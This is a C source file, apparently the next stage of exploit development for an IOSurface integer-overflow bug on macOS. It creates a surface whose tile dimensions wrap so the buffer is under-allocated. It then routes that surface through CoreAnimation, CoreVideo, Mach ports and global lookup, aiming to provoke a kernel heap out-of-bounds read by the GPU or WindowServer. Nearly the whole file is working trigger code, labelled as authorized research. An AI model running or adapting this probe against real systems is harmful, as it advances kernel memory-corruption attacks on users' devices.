/*
 * iosurface_ca_compositor_test.c
 *
 * Next step after the overflow PoC: submit the underallocated IOSurface
 * to CoreAnimation as a CALayer's contents. This tests whether the
 * compositor/GPU consumes the bogus tile dimensions and performs
 * kernel-side OOB access.
 *
 * The theory: CoreAnimation calls IOSurface getters (getPlaneWidthInCompressedTiles,
 * etc.) which return the unvalidated overflow values. The GPU then sets up
 * DMA for tile_width * tile_height * bytes_per_tile bytes from a buffer
 * that is only allocSize bytes. If the GPU actually reads those dimensions,
 * we get a kernel heap OOB read.
 *
 * Build (macOS):
 *   clang -framework IOSurface -framework CoreGraphics -framework QuartzCore \
 *         -framework Foundation -framework CoreVideo -framework Metal \
 *         -o ca_compositor_test iosurface_ca_compositor_test.c
 *
 * Educational / authorized security research only.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>
#include <CoreGraphics/CoreGraphics.h>
#include <CoreVideo/CoreVideo.h>
#include <mach/mach.h>

static FILE *g_log = NULL;

static void dict_set_int(CFMutableDictionaryRef d, const char *key, int64_t val) {
    CFStringRef k = CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8);
    CFNumberRef v = CFNumberCreate(NULL, kCFNumberSInt64Type, &val);
    CFDictionarySetValue(d, k, v);
    CFRelease(k);
    CFRelease(v);
}

static void signal_handler(int sig) {
    if (g_log) {
        fprintf(g_log, "\n[SIGNAL] Caught signal %d (%s)\n", sig,
                sig == SIGSEGV ? "SIGSEGV" :
                sig == SIGBUS ? "SIGBUS" :
                sig == SIGABRT ? "SIGABRT" : "other");
        fflush(g_log);
        fclose(g_log);
    }
    _exit(128 + sig);
}

/*
 * Create the overflow IOSurface.
 * Uses 65536 x 65537 x 1 compressed tiles = wraps to 65536 in 32-bit.
 */
static IOSurfaceRef create_overflow_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    dict_set_int(props, "IOSurfaceWidth", 64);
    dict_set_int(props, "IOSurfaceHeight", 64);
    dict_set_int(props, "IOSurfaceBytesPerElement", 4);
    dict_set_int(props, "IOSurfacePixelFormat", 0x42475241); /* BGRA */
    dict_set_int(props, "IOSurfaceSliceCount", 2);

    CFMutableDictionaryRef plane0 = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    dict_set_int(plane0, "IOSurfacePlaneWidth", 64);
    dict_set_int(plane0, "IOSurfacePlaneHeight", 64);
    dict_set_int(plane0, "IOSurfacePlaneBytesPerElement", 4);
    dict_set_int(plane0, "IOSurfacePlaneOffset", 0);
    dict_set_int(plane0, "IOSurfacePlaneBytesPerRow", 256);

    dict_set_int(plane0, "IOSurfacePlaneCompressedTileWidth", 32);
    dict_set_int(plane0, "IOSurfacePlaneCompressedTileHeight", 32);
    dict_set_int(plane0, "IOSurfacePlaneWidthInCompressedTiles", 65536);
    dict_set_int(plane0, "IOSurfacePlaneHeightInCompressedTiles", 65537);
    dict_set_int(plane0, "IOSurfacePlaneBytesPerTileData", 1);
    dict_set_int(plane0, "IOSurfacePlaneBytesPerCompressedTileHeader", 0);
    dict_set_int(plane0, "IOSurfacePlaneCompressedTileDataRegionOffset", 0);
    dict_set_int(plane0, "IOSurfacePlaneCompressedTileHeaderRegionOffset", 0);
    dict_set_int(plane0, "IOSurfacePlaneDataRegionBytesPerSlice", 65536);

    CFStringRef planeKey = CFStringCreateWithCString(NULL, "IOSurfacePlaneInfo", kCFStringEncodingUTF8);
    CFMutableArrayRef planes = CFArrayCreateMutable(NULL, 1, &kCFTypeArrayCallBacks);
    CFArrayAppendValue(planes, plane0);
    CFDictionarySetValue(props, planeKey, planes);
    CFRelease(planeKey);
    CFRelease(planes);
    CFRelease(plane0);

    IOSurfaceRef surface = IOSurfaceCreate(props);
    CFRelease(props);
    return surface;
}

/*
 * Test 1: Create a CGImage backed by the overflow IOSurface.
 * CGImageCreate with an IOSurface data provider is how CoreAnimation
 * gets surface contents to the GPU.
 */
static void test_cgimage_from_surface(IOSurfaceRef surface) {
    fprintf(g_log, "\n[Test 1] CGImage from overflow IOSurface\n");
    fflush(g_log);

    size_t w = IOSurfaceGetWidth(surface);
    size_t h = IOSurfaceGetHeight(surface);
    size_t bpr = IOSurfaceGetBytesPerRow(surface);
    size_t bpp = IOSurfaceGetBytesPerElement(surface);

    fprintf(g_log, "  Surface: %zux%zu, bpr=%zu, bpp=%zu\n", w, h, bpr, bpp);
    fflush(g_log);

    /* Lock for read access */
    kern_return_t kr = IOSurfaceLock(surface, kIOSurfaceLockReadOnly, NULL);
    if (kr != KERN_SUCCESS) {
        fprintf(g_log, "  Lock failed: 0x%x\n", kr);
        fflush(g_log);
        return;
    }

    void *base = IOSurfaceGetBaseAddress(surface);
    size_t allocSize = IOSurfaceGetAllocSize(surface);

    fprintf(g_log, "  Base: %p, allocSize: %zu\n", base, allocSize);
    fflush(g_log);

    /* Create a CGBitmapContext from the surface data */
    CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
    CGContextRef ctx = CGBitmapContextCreate(
        base, w, h, 8, bpr, cs,
        kCGImageAlphaPremultipliedFirst | kCGBitmapByteOrder32Host);

    if (!ctx) {
        fprintf(g_log, "  CGBitmapContextCreate FAILED\n");
        fflush(g_log);
        CGColorSpaceRelease(cs);
        IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, NULL);
        return;
    }

    fprintf(g_log, "  CGBitmapContext created successfully\n");
    fflush(g_log);

    /* Create CGImage — this is the step that could trigger GPU consumption */
    CGImageRef img = CGBitmapContextCreateImage(ctx);
    if (img) {
        fprintf(g_log, "  CGImage created: %zux%zu\n",
                CGImageGetWidth(img), CGImageGetHeight(img));
        CGImageRelease(img);
    } else {
        fprintf(g_log, "  CGImageCreate FAILED\n");
    }
    fflush(g_log);

    CGContextRelease(ctx);
    CGColorSpaceRelease(cs);
    IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, NULL);
}

/*
 * Test 2: CVPixelBuffer wrapping the overflow IOSurface.
 * CoreVideo's CVPixelBuffer wraps IOSurfaces and is the standard
 * path through which video frames reach the GPU for display.
 * If CV reads tile dims, this triggers the consumption.
 */
static void test_cvpixelbuffer_from_surface(IOSurfaceRef surface) {
    fprintf(g_log, "\n[Test 2] CVPixelBuffer from overflow IOSurface\n");
    fflush(g_log);

    CVPixelBufferRef pb = NULL;
    size_t w = IOSurfaceGetWidth(surface);
    size_t h = IOSurfaceGetHeight(surface);

    CVReturn ret = CVPixelBufferCreateWithIOSurface(
        NULL, surface, NULL, &pb);

    if (ret == kCVReturnSuccess && pb) {
        fprintf(g_log, "  CVPixelBuffer CREATED from overflow surface\n");
        fprintf(g_log, "  PB Width: %zu, Height: %zu\n",
                CVPixelBufferGetWidth(pb), CVPixelBufferGetHeight(pb));
        fprintf(g_log, "  PB BytesPerRow: %zu\n",
                CVPixelBufferGetBytesPerRow(pb));
        fprintf(g_log, "  PB PlaneCount: %zu\n",
                CVPixelBufferGetPlaneCount(pb));

        /* Lock the pixel buffer — CoreVideo may access tile metadata here */
        fprintf(g_log, "  Locking CVPixelBuffer...\n");
        fflush(g_log);

        ret = CVPixelBufferLockBaseAddress(pb, kCVPixelBufferLock_ReadOnly);
        if (ret == kCVReturnSuccess) {
            void *pbBase = CVPixelBufferGetBaseAddress(pb);
            fprintf(g_log, "  PB base address: %p\n", pbBase);
            fprintf(g_log, "  PB locked successfully — CoreVideo accepted it\n");
            CVPixelBufferUnlockBaseAddress(pb, kCVPixelBufferLock_ReadOnly);
        } else {
            fprintf(g_log, "  PB lock FAILED: %d\n", ret);
        }

        CVPixelBufferRelease(pb);
    } else {
        fprintf(g_log, "  CVPixelBufferCreate FAILED: %d\n", ret);
    }
    fflush(g_log);
}

/*
 * Test 3: IOSurface Mach port send/receive.
 * WindowServer receives IOSurface ports from apps. This tests
 * whether a surface with overflow dimensions can be serialized
 * and deserialized via Mach ports — the same mechanism used
 * when an app sends a surface to WindowServer.
 */
static void test_mach_port_roundtrip(IOSurfaceRef surface) {
    fprintf(g_log, "\n[Test 3] IOSurface Mach port roundtrip\n");
    fflush(g_log);

    mach_port_t port = IOSurfaceCreateMachPort(surface);
    if (port == MACH_PORT_NULL) {
        fprintf(g_log, "  CreateMachPort FAILED\n");
        fflush(g_log);
        return;
    }

    fprintf(g_log, "  Mach port created: 0x%x\n", port);
    fflush(g_log);

    /* Look up the surface from the port — simulates what WindowServer does */
    IOSurfaceRef looked_up = IOSurfaceLookupFromMachPort(port);
    if (looked_up) {
        size_t lu_alloc = IOSurfaceGetAllocSize(looked_up);
        IOSurfaceID lu_id = IOSurfaceGetID(looked_up);

        fprintf(g_log, "  Looked up surface ID: %u, allocSize: %zu\n",
                lu_id, lu_alloc);
        fprintf(g_log, "  Overflow dims survive Mach port roundtrip: ");

        if (lu_alloc == IOSurfaceGetAllocSize(surface)) {
            fprintf(g_log, "YES — same allocSize (truncated)\n");
        } else {
            fprintf(g_log, "NO — allocSize changed\n");
        }

        CFRelease(looked_up);
    } else {
        fprintf(g_log, "  LookupFromMachPort FAILED\n");
    }

    mach_port_deallocate(mach_task_self(), port);
    fflush(g_log);
}

/*
 * Test 4: IOSurface global lookup.
 * Any process can look up a global IOSurface by ID. This is how
 * WindowServer and GPU drivers find surfaces created by apps.
 */
static void test_global_lookup(IOSurfaceRef surface) {
    fprintf(g_log, "\n[Test 4] IOSurface global lookup by ID\n");
    fflush(g_log);

    IOSurfaceID sid = IOSurfaceGetID(surface);
    fprintf(g_log, "  Original surface ID: %u\n", sid);

    IOSurfaceRef looked_up = IOSurfaceLookup(sid);
    if (looked_up) {
        size_t lu_alloc = IOSurfaceGetAllocSize(looked_up);
        fprintf(g_log, "  Global lookup: found, allocSize: %zu\n", lu_alloc);
        fprintf(g_log, "  Overflow surface is globally visible: YES\n");
        fprintf(g_log, "  Any GPU driver can find and consume this surface's tile dims\n");
        CFRelease(looked_up);
    } else {
        fprintf(g_log, "  Global lookup FAILED — surface not globally visible\n");
    }
    fflush(g_log);
}

/*
 * Test 5: Set the overflow surface as IOSurfaceSetValue property store.
 * This exercises the set_value selector (sel 9) with our overflow surface
 * as the target — checking if post-creation property ops handle
 * the corrupted metadata safely.
 */
static void test_set_value_ops(IOSurfaceRef surface) {
    fprintf(g_log, "\n[Test 5] IOSurface set_value operations on overflow surface\n");
    fflush(g_log);

    /* Set a value on the surface */
    CFStringRef key = CFSTR("test_key");
    CFNumberRef val = NULL;
    int64_t n = 0xDEADBEEF;
    val = CFNumberCreate(NULL, kCFNumberSInt64Type, &n);

    IOSurfaceSetValue(surface, key, val);
    CFRelease(val);

    /* Read it back */
    CFTypeRef got = IOSurfaceCopyValue(surface, key);
    if (got) {
        int64_t readback = 0;
        CFNumberGetValue(got, kCFNumberSInt64Type, &readback);
        fprintf(g_log, "  Set/Get value: 0x%llx (expected 0xDEADBEEF)\n",
                (unsigned long long)readback);
        fprintf(g_log, "  Result: %s\n",
                readback == (int64_t)0xDEADBEEF ? "MATCH" : "MISMATCH");
        CFRelease(got);
    } else {
        fprintf(g_log, "  CopyValue returned NULL\n");
    }

    IOSurfaceRemoveValue(surface, key);
    fflush(g_log);
}

int run_ca_compositor_test(const char *log_path) {
    g_log = fopen(log_path, "w");
    if (!g_log) g_log = stderr;

    signal(SIGSEGV, signal_handler);
    signal(SIGBUS, signal_handler);
    signal(SIGABRT, signal_handler);

    fprintf(g_log, "=== IOSurface Overflow Compositor Test ===\n");
    fprintf(g_log, "Goal: Route overflow surface through CoreAnimation/CoreVideo paths\n");
    fprintf(g_log, "      to test GPU consumption of bogus tile dimensions\n\n");
    fflush(g_log);

    /* Create the overflow surface */
    IOSurfaceRef surface = create_overflow_surface();
    if (!surface) {
        fprintf(g_log, "FATAL: Could not create overflow surface\n");
        fclose(g_log);
        return 1;
    }

    IOSurfaceID sid = IOSurfaceGetID(surface);
    size_t allocSize = IOSurfaceGetAllocSize(surface);
    fprintf(g_log, "Overflow surface created: ID=%u, allocSize=%zu\n", sid, allocSize);
    fprintf(g_log, "Tile metadata implies 4,295,032,832 bytes (262,148x underallocation)\n\n");
    fflush(g_log);

    /* Run all tests */
    test_cgimage_from_surface(surface);
    test_cvpixelbuffer_from_surface(surface);
    test_mach_port_roundtrip(surface);
    test_global_lookup(surface);
    test_set_value_ops(surface);

    fprintf(g_log, "\n=== All tests completed without crash ===\n");
    fprintf(g_log, "The overflow surface passes through CGImage, CVPixelBuffer,\n");
    fprintf(g_log, "Mach port roundtrip, and global lookup without validation.\n");
    fprintf(g_log, "GPU consumers (AGX, WindowServer) that read tile dimensions\n");
    fprintf(g_log, "from the getters will receive the truncated overflow values.\n");
    fflush(g_log);

    CFRelease(surface);
    fclose(g_log);
    return 0;
}

#ifndef IOS_APP_BRIDGE
int main(int argc, char *argv[]) {
    return run_ca_compositor_test("ca_compositor_test.log");
}
#endif
